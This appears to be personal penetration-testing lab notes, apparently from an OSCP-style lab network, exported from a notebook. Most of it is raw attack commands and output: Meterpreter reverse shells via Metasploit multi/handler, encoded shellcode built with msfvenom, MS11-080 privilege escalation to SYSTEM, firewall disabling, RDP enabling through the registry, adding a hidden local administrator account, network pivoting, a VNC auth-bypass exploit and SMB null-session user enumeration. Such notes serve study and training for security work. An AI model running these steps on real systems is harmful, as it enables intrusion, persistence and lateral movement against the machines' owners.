msf exploit(multi/handler) > options


Module options (exploit/multi/handler):


  Name Current Setting Required Description
  ---- --------------- -------- -----------



Payload options (windows/meterpreter/reverse_nonx_tcp):


  Name        Current Setting Required Description
  ----    --------------- -------- -----------
 EXITFUNC process                  yes    Exit technique (Accepted: '', seh, thread,
process, none)
  LHOST                   yes       The listen address

## Page 379

LPORT     443 yes      The listen port



Exploit target:


//this will make sure you have been migrated to a more stable process :)


Can also be done manual " migrate <current pid> -P <newpid> "
Make sure you set the : set AutoRunScript post/windows/manage/migrate
^Cmsf exploit(multi/handler) > run


[*] Started reverse TCP handler on 10.11.0.72:443
[*] Transmitting intermediate stager for over-sized stage...(216 bytes)
[*] Sending stage (179779 bytes) to 10.11.1.226


[*] Meterpreter session 21 opened (10.11.0.72:443 -> 10.11.1.226:1036) at
2018-05-04 15:42:12 +0100
[*] Session ID 21 (10.11.0.72:443 -> 10.11.1.226:1036) processing
AutoRunScript 'post/windows/manage/migrate'
[*] Running module against JOE
[*] Current server process: tftpd.exe (3244)
[*] Spawning notepad.exe process to migrate to
[+] Migrating to 2192




//commands ran



msfvenom -p - -b \x00 -a x86 --platform Windows -e x86/shikata_ga_nai -f
python
 134 cat payload

## Page 380

135 hexdump -C payload
 136 ruby /usr/share/metasploit-framework/tools/nasm_shell.rb
 137 locate nasm_shell
 138 ruby /usr/share/metasploit-framework/tools/exploit/nasm_shell.rb
 139 perl -e 'print "\x81\xec\xac\x0d\x00\x00"' > stackadj
 140 cat stackadj payload > shellcode
 141 hexdump -C shellcode
 142 cat shellcode | msfencode -b '\x00' -e x86/shikata_ga_nai -t python
 143 cat shellcode




[*] Started reverse TCP handler on 10.11.0.72:443
[*] Transmitting intermediate stager for over-sized stage...(216 bytes)
[*] Sending stage (179779 bytes) to 10.11.1.226
[*] Meterpreter session 4 opened (10.11.0.72:443 -> 10.11.1.226:1044) at
2018-05-04 16:59:56 +0100
[*] Session ID 4 (10.11.0.72:443 -> 10.11.1.226:1044) processing AutoRunScript
'post/windows/manage/migrate'
[*] Running module against JOE
[*] Current server process: tftpd.exe (3316)
[*] Spawning notepad.exe process to migrate to
[+] Migrating to 2180




[*] Started reverse TCP handler on 10.11.0.72:443
[*] Transmitting intermediate stager for over-sized stage...(216 bytes)
[*] Sending stage (179779 bytes) to 10.11.1.226
[*] Meterpreter session 22 opened (10.11.0.72:443 -> 10.11.1.226:1131) at
2018-05-04 17:18:31 +0100

## Page 381

meterpreter > shell


[*] Session ID 22 (10.11.0.72:443 -> 10.11.1.226:1131) processing
AutoRunScript 'post/windows/manage/migrate'
[*] Running module against JOE
Microsoft Windows [Version 5.2.3790]
(C) Copyright 1985-2003 Microsoft Corp.


C:\WINDOWS\system32>[*] Current server process: tftpd.exe (3660)
[*] Spawning notepad.exe process to migrate to
[+] Migrating to 1912



//exploiting MS11-080 AFD.sys

https://github.com/AusJock/Privilege-Escalation/blob/master/Windows/MS11-080%20-
%20AFD.sys/MS11-080.exe




Dir /a is needed coz the administrator account is hidden



C:\Documents and Settings\Administrator\Desktop>dir /a
dir /a
Volume in drive C has no label.
Volume Serial Number is 801B-EF81

Directory of C:\Documents and Settings\Administrator\Desktop

08/18/2015 02:14 AM <DIR>        .
08/18/2015 02:14 AM <DIR>        ..
05/20/2016 10:30 PM         32 network-secret.txt
02/26/2015 07:23 PM         35 proof.txt
       2 File(s)    67 bytes

## Page 382

2 Dir(s) 5,655,322,624 bytes free

C:\Documents and Settings\Administrator\Desktop>type proof.txt
type proof.txt
638cbe42cd7024845755ab4d8ce40c0d

C:\Documents and Settings\Administrator\Desktop>type network-secret.txt
type network-secret.txt
7eab8563146f16140c769072580cbcb3
C:\Documents and Settings\Administrator\Desktop>whoami
whoami
nt authority\system

C:\Documents and Settings\Administrator\Desktop>

## Page 383

once you disable the firewall you can use

ms08-067 to exploit from metaploit

//how to disbale fw

netsh firewall set service remotedesktop enable

## Page 384

reg add
"HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal Server"
/v fDenyTSConnections /t REG_DWORD /d 0 /f

netsh firewall set service remotedesktop enable



route add 10.1.1.0 255.255.255.0 4
then start socks4 proxy server....
u can then use proxychains to "socksify" anythin


//Network Pivioting
so to piviot to another network

- you need to first add the route to your session so :

route add 10.1.1.0 255.255.255.0 <session numbner >

Then check the route by doing "route get <subnet network/ 10.1.1.1"

if it is not what you want then delete it all "route flash "

so after checking the route is added correctly

we can use the below aux scanner to scan for the subnet
aux/scanner/portscan/tcp



psexec \\joe reg add "hklm\system\currentcontrolset\control\terminal server"
/f /v fDenyTSConnections /t REG_DWORD /d 0




//how to disable fw

netsh firewall set service remotedesktop enable

## Page 385

//adding behnam and also enabling RDP


C:\WINDOWS>cd system32
cd system32

C:\WINDOWS\system32>hostname
hostname
joe



C:\WINDOWS\system32>
psexec \\joe reg add "hklm\system\currentcontrolset\control\terminal server"
/f /v fDenyTSConnections /t REG_DWORD /d 0

C:\WINDOWS\system32>psexec \\joe reg add
"hklm\system\currentcontrolset\control\terminal server" /f /v
fDenyTSConnections /t REG_DWORD /d 0
'psexec' is not recognized as an internal or external command,
operable program or batch file.


//rdp enable

C:\WINDOWS\system32>reg add
"HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal Server"
/v fDenyTSConnections /t REG_DWORD /d 0 /f
reg add
"HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal Server"
/v fDenyTSConnections /t REG_DWORD /d 0 /f
The operation completed successfully.

//add behnam

C:\WINDOWS\system32>net user behnam behnam /add

## Page 386

net user behnam behnam /add
The command completed successfully.


C:\WINDOWS\system32>whoami
whoami
joe\joe


//add behnam to administrators


C:\WINDOWS\system32>net localgroup administrators behnam /add
net localgroup administrators behnam /add
The command completed successfully.
Write the notes foir

netsh firewall set opmode disable

From <https://ccm.net/faq/994-enabling-disabling-the-firewall-using-command-line>




Tools to play with
06 May 2018
02:52


The use of powersploit

https://github.com/PowerShellMafia/PowerSploit/tree/master/Privesc

The use of minizik on kali

S

Sqlserver stuff withj 227
BOF and also tunneling play with them .


https://www.google.com/search?client=ubuntu&channel=fs&q=nishang&ie=utf-8&oe=utf-8

## Page 387

Good tools

https://github.com/Muhammd/Awesome-Pentest
https://github.com/Muhammd/Awesome-Hacking#awesome-honeypots



227
Sunday, May 6, 2018
4:41 PM


The use of VNC bypass authencation I was managed to get access to the box
which it had the password and username on it

proof.txt

257ea6949c88af6e0b160805b34fdab5


https://www.exploit-db.com/exploits/36932/
python '/root/Downloads/36932.py'

Enumeration shows multiple ways to get in , try the use of sqlmap or some tool
similar to it

It is also vulnerable to (MS08-067) using nmap


FTP u can upload so can smb using nullsessions.


The details of the commands used are below :

KEY COMMANDS :


//enumeration for smb

//checking the shares as normal

## Page 388

oot@kali:~# smbclient -L //10.11.1.227
WARNING: The "syslog" option is deprecated
Enter WORKGROUP\root's password:

    Sharename      Type Comment
    --------- ---- -------
    IPC$       IPC    Remote IPC
    share       Disk
    ADMIN$        Disk Remote Admin
    C$        Disk Default share

    Server           Comment
    ---------      -------

    Workgroup       Master
    --------- -------



//try to connect

so i am just logged into the SMB now :

smbclient //10.11.1.227/IPC$ -N
smbclient //10.11.1.227/share -N -->




Nmap scan report for 10.11.1.227
Host is up (0.12s latency).
Not shown: 987 closed ports
PORT STATE SERVICE VERSION
21/tcp open ftp         Microsoft ftpd 5.0
25/tcp open smtp         Microsoft ESMTP 5.0.2195.5329
80/tcp open http         Microsoft IIS httpd 5.0
135/tcp open msrpc          Microsoft Windows RPC
139/tcp open netbios-ssn Microsoft Windows netbios-ssn
443/tcp open https?

## Page 389

445/tcp open microsoft-ds Microsoft Windows 2000 microsoft-ds
1025/tcp open msrpc      Microsoft Windows RPC
1026/tcp open msrpc      Microsoft Windows RPC
1028/tcp open msrpc      Microsoft Windows RPC
3372/tcp open msdtc      Microsoft Distributed Transaction Coordinator
5800/tcp open vnc-http RealVNC 4.0 (resolution: 400x250; VNC TCP port:
5900) --> vuln
5900/tcp open vnc      VNC (protocol 3.8)
1025/tcp open NFS-or-IIS
1026/tcp open LSA-or-nterm
1028/tcp open unknown


MAC Address: 00:50:56:B8:CB:DB (VMware)
Service Info: Host: jd.acme.local; OSs: Windows, Windows 2000; CPE:
cpe:/o:microsoft:windows, cpe:/o:microsoft:windows_2000

Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at
https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 65.23 seconds
      Raw packets sent: 1117 (49.132KB) | Rcvd: 1077 (43.120KB)
root@kali:~#


enum4linux run that it will give you everything you need to know if it has Null
session or not !

using the tool gave the list of uers on the machine : rpcclient -U "" 10.11.1.227

rpcclient $> enumdomusers
user:[admin] rid:[0x3ef]
user:[Administrator] rid:[0x1f4]
user:[backup] rid:[0x3ee]
user:[david] rid:[0x3f1]
user:[gary] rid:[0x3f5]
user:[Guest] rid:[0x1f5]
user:[homer] rid:[0x3f9]
user:[IUSR_SRV2] rid:[0x3fc]
user:[IWAM_SRV2] rid:[0x3fb]

## Page 390

user:[john] rid:[0x3f2]
user:[lee] rid:[0x3f7]
user:[lisa] rid:[0x3f3]
user:[mark] rid:[0x3f4]
user:[ned] rid:[0x3f8]
user:[nick] rid:[0x3f6]
user:[simon] rid:[0x3f0]
user:[sqlusr] rid:[0x3ed]
user:[todd] rid:[0x3fa]
user:[TsInternetUser] rid:[0x3e8]
rpcclient $>



//SMB 445

smb-os-discovery:
| OS: Windows 2000 (Windows 2000 LAN Manager)
| OS CPE: cpe:/o:microsoft:windows_2000::-
| Computer name: jd
| NetBIOS computer name: JD\x00
| Workgroup: WORKGROUP\x00
|_ System time: 2018-05-06T13:53:40+02:00
| smb-security-mode:
| account_used: guest
| authentication_level: user
| challenge_response: supported
|_ message_signing: disabled (dangerous, but default)
|_smbv2-enabled: Server doesn't support SMBv2 protocol



Service Info: Host: jd.acme.local; OSs: Windows, Windows 2000; CPE:
cpe:/o:microsoft:windows, cpe:/o:microsoft:windows_2000

Host script results:
|_clock-skew: mean: -2m14s, deviation: 0s, median: -2m14s
| ms-sql-info:
| Windows server name: JD
| 10.11.1.227\MSSQLSERVER:
